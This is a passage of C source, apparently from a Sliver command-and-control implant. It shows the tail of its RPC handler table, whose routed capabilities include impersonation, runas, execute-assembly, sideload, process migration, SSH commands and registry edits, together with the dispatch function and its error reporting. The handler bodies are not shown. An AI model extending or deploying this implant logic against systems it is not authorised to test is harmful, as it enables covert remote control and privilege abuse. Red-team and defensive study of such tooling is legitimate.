    {SLIVER_MSG_IMPERSONATE_REQ, SLIVER_MSG_IMPERSONATE, handle_impersonate},
    {SLIVER_MSG_START_SERVICE_REQ, SLIVER_MSG_START_SERVICE, handle_start_service},
#endif
#if !defined(_WIN32)
    {SLIVER_MSG_KILL_SESSION_REQ, 0, handle_kill_session_posix},
    {SLIVER_MSG_SET_ENV_REQ, SLIVER_MSG_SET_ENV, handle_setenv_posix},
    {SLIVER_MSG_UNSET_ENV_REQ, SLIVER_MSG_UNSET_ENV, handle_unsetenv_posix},
    {SLIVER_MSG_IMPERSONATE_REQ, SLIVER_MSG_IMPERSONATE, handle_impersonate},
    {SLIVER_MSG_START_SERVICE_REQ, SLIVER_MSG_START_SERVICE, handle_start_service},
    {SLIVER_MSG_RUNAS_REQ, SLIVER_MSG_RUNAS, handle_runas},
    {SLIVER_MSG_TASK_REQ, SLIVER_MSG_TASK_REQ, handle_task},
    {SLIVER_MSG_INVOKE_EXECUTE_ASSEMBLY_REQ, SLIVER_MSG_EXECUTE_ASSEMBLY,
     handle_execute_assembly},
    {SLIVER_MSG_SIDELOAD_REQ, SLIVER_MSG_SIDELOAD, handle_sideload},
    {SLIVER_MSG_INVOKE_MIGRATE_REQ, SLIVER_MSG_INVOKE_MIGRATE_REQ, handle_migrate},
    {SLIVER_MSG_REGISTER_EXTENSION_REQ, SLIVER_MSG_REGISTER_EXTENSION_REQ,
     handle_register_extension},
    {SLIVER_MSG_LIST_EXTENSIONS_REQ, SLIVER_MSG_LIST_EXTENSIONS_REQ, handle_list_extensions},
    {SLIVER_MSG_CALL_EXTENSION_REQ, SLIVER_MSG_CALL_EXTENSION_REQ, handle_call_extension},
    {SLIVER_MSG_SSH_COMMAND_REQ, SLIVER_MSG_SSH_COMMAND_REQ, handle_ssh_command},
    {SLIVER_MSG_MEMFILES_LIST_REQ, SLIVER_MSG_LS, handle_memfiles_unsupported_posix},
    {SLIVER_MSG_MEMFILES_ADD_REQ, SLIVER_MSG_MEMFILES_ADD, handle_memfiles_unsupported_posix},
    {SLIVER_MSG_MEMFILES_RM_REQ, SLIVER_MSG_MEMFILES_RM, handle_memfiles_unsupported_posix},
#endif
#if defined(_WIN32)
    {SLIVER_MSG_REGISTRY_READ_REQ, SLIVER_MSG_REGISTRY_READ_REQ, handle_reg_read},
    {SLIVER_MSG_REGISTRY_WRITE_REQ, SLIVER_MSG_REGISTRY_WRITE_REQ, handle_reg_write},
    {SLIVER_MSG_REGISTRY_CREATE_KEY_REQ, SLIVER_MSG_REGISTRY_CREATE_KEY_REQ,
     handle_reg_create},
    {SLIVER_MSG_REGISTRY_SUBKEYS_LIST_REQ, SLIVER_MSG_REGISTRY_SUBKEYS_LIST_REQ,
     handle_reg_subkeys},
    {SLIVER_MSG_REGISTRY_LIST_VALUES_REQ, SLIVER_MSG_REGISTRY_LIST_VALUES_REQ,
     handle_reg_values},
    {SLIVER_MSG_REGISTRY_DELETE_KEY_REQ, SLIVER_MSG_REGISTRY_DELETE_KEY_REQ,
     handle_reg_delete},
#endif
    {SLIVER_MSG_CP_REQ, SLIVER_MSG_CP, handle_cp_async},
    {SLIVER_MSG_MV_REQ, SLIVER_MSG_MV, handle_mv_async},
    {SLIVER_MSG_CHMOD_REQ, SLIVER_MSG_CHMOD, handle_chmod_async},
    {SLIVER_MSG_CHTIMES_REQ, SLIVER_MSG_CHTIMES, handle_chtimes_async},
    {SLIVER_MSG_CURRENT_TOKEN_OWNER_REQ, SLIVER_MSG_CURRENT_TOKEN_OWNER,
     sliver_rpc_handle_token_owner},
};

void sliver_rpc_result_free(sliver_rpc_result_t *result) {
  if (result == NULL) {
    return;
  }
  sliver_buf_free(&result->message);
  result->handled = 0;
  result->no_response = 0;
  result->resp_type = 0;
}

/* --- transport reply budget --------------------------------------------- */
/* Set by the mode once the channel is dialed: 0 means "no practical limit". DNS
 * sets it to ~48 KiB, because one envelope there costs ~1900 single-packet queries
 * and the server's RPC deadline expires long before the transfer finishes. */
static size_t g_rpc_reply_limit = 0;

void sliver_rpc_set_reply_limit(size_t limit) {
  g_rpc_reply_limit = limit;
}

size_t sliver_rpc_reply_limit(void) {
  return g_rpc_reply_limit;
}
/* --- readable handler failures ------------------------------------------ */
/* A handler that returns -1 used to surface as UnknownMessageType on the peer, so
 * the operator saw "message type unknown" instead of the real reason. Handlers can
 * record a one-line reason here; dispatch then answers with the expected response
 * type carrying Response.Err. */
static char g_rpc_err[192];

void sliver_rpc_set_error(const char *fmt, ...) {
  va_list ap;
  if (fmt == NULL) {
    g_rpc_err[0] = '\0';
    return;
  }
  va_start(ap, fmt);
  vsnprintf(g_rpc_err, sizeof(g_rpc_err), fmt, ap);
  va_end(ap);
}

static const char *rpc_error_text(uint32_t type) {
  static char buf[224];
  if (g_rpc_err[0] != '\0') {
    return g_rpc_err;
  }
  (void)snprintf(buf, sizeof(buf), "rpc: message type %u failed", (unsigned)type);
  return buf;
}

/* --- Ping (P0) ---------------------------------------------------------- */
static int handle_ping_impl(const sliver_envelope_t *req, sliver_buf_t *out) {
  int32_t nonce = 0;
  /* Ping is special: the answer is the request message with the same nonce. */
  (void)sliver_ping_decode_nonce(req->data, req->data_len, &nonce);
  return sliver_ping_encode(out, nonce);
}

/* --- Windows-only commands on other platforms ---------------------------- */
#if !defined(_WIN32)
/* The platform stubs (registry/services/token/screenshot/privs/dllload) return a
 * bare -1, which surfaced as a generic "cannot ..." message. Name the real reason
 * instead: these features are Windows concepts, not implant bugs. The whole block
 * compiles out on Windows, so the verified build is untouched. */
static const struct {
  uint32_t type;
  const char *name;
} g_windows_only[] = {
    {SLIVER_MSG_REGISTRY_READ_REQ, "registry read"},
    {SLIVER_MSG_REGISTRY_WRITE_REQ, "registry write"},
    {SLIVER_MSG_REGISTRY_CREATE_KEY_REQ, "registry create-key"},
    {SLIVER_MSG_REGISTRY_SUBKEYS_LIST_REQ, "registry subkeys"},
    {SLIVER_MSG_REGISTRY_LIST_VALUES_REQ, "registry values"},
    {SLIVER_MSG_REGISTRY_DELETE_KEY_REQ, "registry delete-key"},
    {SLIVER_MSG_REGISTRY_READ_HIVE_REQ, "registry read-hive"},
    {SLIVER_MSG_SERVICES_REQ, "services"},
    {SLIVER_MSG_SERVICE_DETAIL_REQ, "services info"},
    {SLIVER_MSG_STOP_SERVICE_REQ, "services stop"},
    {SLIVER_MSG_REMOVE_SERVICE_REQ, "services remove"},
    {SLIVER_MSG_START_SERVICE_BY_NAME_REQ, "services start"},
    {SLIVER_MSG_MAKE_TOKEN_REQ, "make-token"},
    {SLIVER_MSG_REV_TO_SELF_REQ, "rev2self"},
    {SLIVER_MSG_INVOKE_GETSYSTEM_REQ, "getsystem"},
    {SLIVER_MSG_CURRENT_TOKEN_OWNER_REQ, "whoami"},
    {SLIVER_MSG_SCREENSHOT_REQ, "screenshot"},
    {SLIVER_MSG_SPAWN_DLL_REQ, "spawn-dll"},
    {SLIVER_MSG_GETPRIVS_REQ, "getprivs"},
    {SLIVER_MSG_MOUNT_REQ, "mount"},
};

static const char *windows_only_name(uint32_t type) {
  size_t i;
  for (i = 0; i < sizeof(g_windows_only) / sizeof(g_windows_only[0]); ++i) {
    if (g_windows_only[i].type == type) {
      return g_windows_only[i].name;
    }
  }
  return NULL;
}
#endif

void sliver_rpc_dispatch(const sliver_envelope_t *req, sliver_rpc_result_t *result) {
  size_t i;

  if (result == NULL) {
    return;
  }
  sliver_buf_init(&result->message);
  result->handled = 0;
  result->no_response = 0;
  result->resp_type = 0;
  if (req == NULL) {
    return;
  }
  g_rpc_err[0] = '\0'; /* never let a previous failure leak into this one */
  for (i = 0; i < sizeof(g_handlers) / sizeof(g_handlers[0]); ++i) {
    if (g_handlers[i].req_type != req->type) {
      continue;
    }
    {
      int hrc;
#if !defined(_WIN32)
      {
        const char *only = windows_only_name(req->type);
        if (only != NULL) {
          char only_msg[128];
          (void)snprintf(only_msg, sizeof(only_msg), "%s: unsupported on this platform", only);
          LOG_WARN("rpc: %s", only_msg);
          result->handled = g_handlers[i].resp_type != 0;
          result->resp_type = g_handlers[i].resp_type;
          if (result->handled) {
            (void)sliver_empty_response_encode(&result->message, only_msg);
          }
          return;
        }
      }
#endif
      /* Which handler a message id actually hits: `execute` and
       * `execute -o` arrive as ExecuteReq(44) and ExecuteWindowsReq(70)
       * respectively, and guessing wrong wasted a debugging round. */
      LOG_DEBUG("rpc: type %u -> handler table row %u", req->type, (unsigned)i);
      hrc = g_handlers[i].fn(req, &result->message);
      result->handled = 1;
      if (hrc == -2) {
        /* Handler replied (or deliberately stayed silent) itself. */
        result->no_response = 1;
        result->resp_type = 0;
        sliver_buf_free(&result->message);
        sliver_buf_init(&result->message);
      } else if (hrc == 0) {
        result->resp_type = g_handlers[i].resp_type;
      } else if (g_handlers[i].resp_type != 0) {
        /* Handler failed, but the response type is known: answer with it carrying
         * Response.Err so the operator sees the real reason (a bare
         * UnknownMessageType hides every failure behind "unknown type"). */
        LOG_ERROR("rpc: handler for type %u failed: %s", req->type, rpc_error_text(req->type));
        sliver_buf_free(&result->message);
        sliver_buf_init(&result->message);
        if (sliver_empty_response_encode(&result->message, rpc_error_text(req->type)) != 0) {
          result->handled = 0;
          result->resp_type = 0;
        } else {
          result->handled = 1;
          result->resp_type = g_handlers[i].resp_type;
        }
      } else {
        /* Fire-and-forget row: there is no response type to answer on, and replying
         * UnknownMessageType would tell the server "this implant does not know the
         * message" - a lie that hides the real failure. Stay silent and log instead. */
        LOG_ERROR("rpc: handler for type %u failed (fire-and-forget row, no reply sent)",
                  req->type);
        result->handled = 0;
        result->no_response = 1;
        result->resp_type = 0;
        sliver_buf_free(&result->message);
        sliver_buf_init(&result->message);
      }
    }
    return;
  }
}
/* --- handler table introspection (tests) --------------------------------- */
size_t sliver_rpc_table_count(void) {
  return sizeof(g_handlers) / sizeof(g_handlers[0]);
}

int sliver_rpc_table_info(size_t index, uint32_t *req_type, uint32_t *resp_type,
                          int *has_handler) {
  size_t count = sizeof(g_handlers) / sizeof(g_handlers[0]);

  if (index >= count) {
    return -1;
  }
  if (req_type != NULL) {
    *req_type = g_handlers[index].req_type;
  }
  if (resp_type != NULL) {
    *resp_type = g_handlers[index].resp_type;
  }
  if (has_handler != NULL) {
    *has_handler = g_handlers[index].fn != NULL;
  }
  return 0;
}
